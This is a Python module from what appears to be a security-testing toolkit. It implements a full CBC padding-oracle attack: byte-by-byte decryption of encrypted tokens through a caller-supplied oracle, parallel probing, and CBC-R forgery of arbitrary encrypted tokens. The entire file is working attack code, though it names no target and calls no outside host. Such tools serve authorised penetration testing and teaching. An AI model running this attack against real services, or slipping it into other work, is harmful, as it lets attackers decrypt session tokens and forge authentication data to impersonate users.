"""CBC padding-oracle decryption and CBC-R token forgery.

The module is deliberately transport-agnostic: the caller supplies an
``oracle`` callable that returns ``True`` when the target accepts the padding
of a token and ``False`` when it rejects it. :mod:`modecrypt.attacks.cbc.http_oracle`
provides one HTTP implementation, but a test double or another transport can be
used just as easily.

The attack is only useful when an endpoint leaks a reliable difference between
valid and invalid padding. Run
:func:`modecrypt.attacks.cbc.oracle_detector.detect_padding_oracle` first and do
not proceed on an ``INCONCLUSIVE`` or ``NO_ORACLE`` result.
"""

from __future__ import annotations

import os
import threading
import time
from collections.abc import Callable
from concurrent.futures import ThreadPoolExecutor, as_completed

from modecrypt.attacks.cbc import pkcs7

Oracle = Callable[[bytes], bool]


class PaddingOracleError(RuntimeError):
    """Raised when the oracle stops producing usable answers."""


class PaddingOracleAttack:
    """Recover plaintext and forge tokens through a CBC padding oracle."""

    def __init__(
        self,
        oracle: Oracle,
        *,
        block_size: int = pkcs7.BLOCK_SIZE,
        delay: float = 0.0,
        workers: int = 1,
        progress: Callable[[int, int], None] | None = None,
    ) -> None:
        if block_size < 2:
            raise ValueError("block size must be at least 2 bytes")
        if delay < 0:
            raise ValueError("delay must not be negative")
        if workers < 1:
            raise ValueError("workers must be at least 1")
        if progress is not None and not callable(progress):
            raise TypeError("progress must be callable or None")
        self.oracle = oracle
        self.block_size = block_size
        self.delay = delay
        self.workers = workers
        self.progress = progress
        self.probes = 0
        self._probes_lock = threading.Lock()
        self._progress_done = 0
        self._progress_total = 0

    def decrypt(self, ciphertext: bytes, iv: bytes) -> bytes:
        """Decrypt raw CBC ciphertext (without a prepended IV)."""
        self._check_ciphertext(ciphertext)
        if len(iv) != self.block_size:
            raise ValueError("IV must be exactly one block")

        self._start_progress(len(ciphertext))
        plaintext = bytearray()
        previous = iv
        for offset in range(0, len(ciphertext), self.block_size):
            block = ciphertext[offset : offset + self.block_size]
            plaintext.extend(self._decrypt_block(block, previous))
            previous = block
        return bytes(plaintext)

    def decrypt_token(
        self,
        token: bytes,
        *,
        unpad: bool = False,
    ) -> bytes:
        """Decrypt a token whose first block is the IV."""
        if len(token) <= self.block_size or len(token) % self.block_size:
            raise ValueError("token must contain an IV plus at least one ciphertext block")

        plaintext = self.decrypt(token[self.block_size :], token[: self.block_size])
        return pkcs7.unpad(plaintext, self.block_size) if unpad else plaintext

    def encrypt(
        self,
        plaintext: bytes,
        *,
        pad: bool = True,
        seed_block: bytes | None = None,
    ) -> tuple[bytes, bytes]:
        """Encrypt with CBC-R and return ``(iv, ciphertext)``.

        CBC-R uses the decryption oracle backwards. Set ``pad=False`` when the
        forged plaintext must be an exact multiple of the block size, such as
        when replacing a same-length field inside an existing token.
        """
        if not isinstance(plaintext, (bytes, bytearray)):
            raise TypeError("plaintext must be bytes")

        data = pkcs7.pad(bytes(plaintext), self.block_size) if pad else bytes(plaintext)
        if not data or len(data) % self.block_size:
            raise ValueError("plaintext must be a non-empty multiple of the block size")
        if seed_block is not None and len(seed_block) != self.block_size:
            raise ValueError("seed block must be exactly one block")

        blocks = [
            data[offset : offset + self.block_size]
            for offset in range(0, len(data), self.block_size)
        ]

        self._start_progress(len(data))
        ciphertext = [b""] * len(blocks)
        current = seed_block or os.urandom(self.block_size)
        for index in range(len(blocks) - 1, -1, -1):
            intermediate = self._recover_intermediate(current)
            ciphertext[index] = current
            current = _xor(intermediate, blocks[index])

        return current, b"".join(ciphertext)

    def encrypt_token(
        self,
        plaintext: bytes,
        *,
        pad: bool = True,
        seed_block: bytes | None = None,
    ) -> bytes:
        """Encrypt with CBC-R and return ``iv + ciphertext``."""
        iv, ciphertext = self.encrypt(plaintext, pad=pad, seed_block=seed_block)
        return iv + ciphertext

    def _decrypt_block(self, block: bytes, previous: bytes) -> bytes:
        return _xor(self._recover_intermediate(block), previous)

    def _recover_intermediate(self, block: bytes) -> bytes:
        """Return ``D(block)`` by finding the plaintext of a one-block message."""
        if len(block) != self.block_size:
            raise ValueError("ciphertext block has the wrong length")

        intermediate = bytearray(self.block_size)

        for position in range(self.block_size - 1, -1, -1):
            padding_value = self.block_size - position
            crafted = bytearray(self.block_size)
            for known in range(position + 1, self.block_size):
                crafted[known] = intermediate[known] ^ padding_value

            if self.workers == 1:
                matched = self._find_guess_sequential(bytes(crafted), block, position)
            else:
                matched = self._find_guess_parallel(bytes(crafted), block, position)

            if matched is None:
                raise PaddingOracleError(
                    f"no valid padding found for byte {position} after 256 guesses"
                )
            intermediate[position] = matched ^ padding_value
            self._advance_progress()

        return bytes(intermediate)

    def _find_guess_sequential(self, crafted: bytes, block: bytes, position: int) -> int | None:
        for guess in range(256):
            if self._guess_matches(crafted, block, position, guess):
                return guess
        return None

    def _find_guess_parallel(self, crafted: bytes, block: bytes, position: int) -> int | None:
        executor = ThreadPoolExecutor(max_workers=min(self.workers, 256))
        try:
            futures = {
                executor.submit(self._guess_matches, crafted, block, position, guess): guess
                for guess in range(256)
            }
            for future in as_completed(futures):
                if future.result():
                    for pending in futures:
                        pending.cancel()
                    return futures[future]
            return None
        finally:
            executor.shutdown(wait=True, cancel_futures=True)

    def _guess_matches(
        self,
        crafted: bytes,
        block: bytes,
        position: int,
        guess: int,
    ) -> bool:
        candidate = bytearray(crafted)
        candidate[position] = guess
        if not self._query(bytes(candidate) + block):
            return False

        if position == self.block_size - 1:
            # A valid last byte can also mean padding of 0x02..0x10.
            # Change the preceding plaintext byte; only true 0x01
            # padding survives that change.
            confirmation = bytearray(candidate)
            confirmation[position - 1] ^= 0x01
            return self._query(bytes(confirmation) + block)

        return True

    def _query(self, token: bytes) -> bool:
        with self._probes_lock:
            self.probes += 1
        if self.delay:
            time.sleep(self.delay)
        try:
            return bool(self.oracle(token))
        except Exception as error:
            raise PaddingOracleError(f"oracle query failed: {error}") from error

    def _check_ciphertext(self, ciphertext: bytes) -> None:
        if not ciphertext or len(ciphertext) % self.block_size:
            raise ValueError("ciphertext must be a non-empty multiple of the block size")

    def _start_progress(self, total: int) -> None:
        self._progress_done = 0
        self._progress_total = total

    def _advance_progress(self) -> None:
        self._progress_done += 1
        if self.progress is not None:
            self.progress(self._progress_done, self._progress_total)


def _xor(left: bytes, right: bytes) -> bytes:
    return bytes(a ^ b for a, b in zip(left, right))
